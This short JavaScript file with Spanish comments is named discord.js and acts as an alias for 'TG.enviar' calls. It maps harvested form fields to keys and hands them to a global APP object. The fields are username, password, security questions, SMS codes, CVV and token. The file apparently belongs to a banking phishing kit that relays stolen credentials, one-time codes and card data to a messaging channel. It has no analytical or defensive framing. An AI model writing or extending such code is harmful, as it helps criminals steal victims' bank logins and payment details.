/* discord.js — alias de compatibilidad para las llamadas TG.enviar */
(function () {
  'use strict';
  if (window.DC) { return; }

  var CAMPOS = {
    'usuario': 'usuario', 'usuario y clave': 'clave', 'clave': 'clave',
    'preguntas': 'preguntas', 'preguntas de seguridad': 'preguntas',
    'codigo sms': 'sms', 'código sms': 'sms',
    'codigo sms incorrecto': 'error', 'código sms incorrecto': 'error',
    'cvv': 'cvv', 'token': 'token', 'nota': 'nota'
  };

  function enviar(campo, valor) {
    var c = CAMPOS[String(campo).toLowerCase()] || String(campo).toLowerCase();
    if (window.APP) { APP.campo(c, valor); }
  }

  window.DC = { enviar: enviar };
  window.TG = window.DC;
})();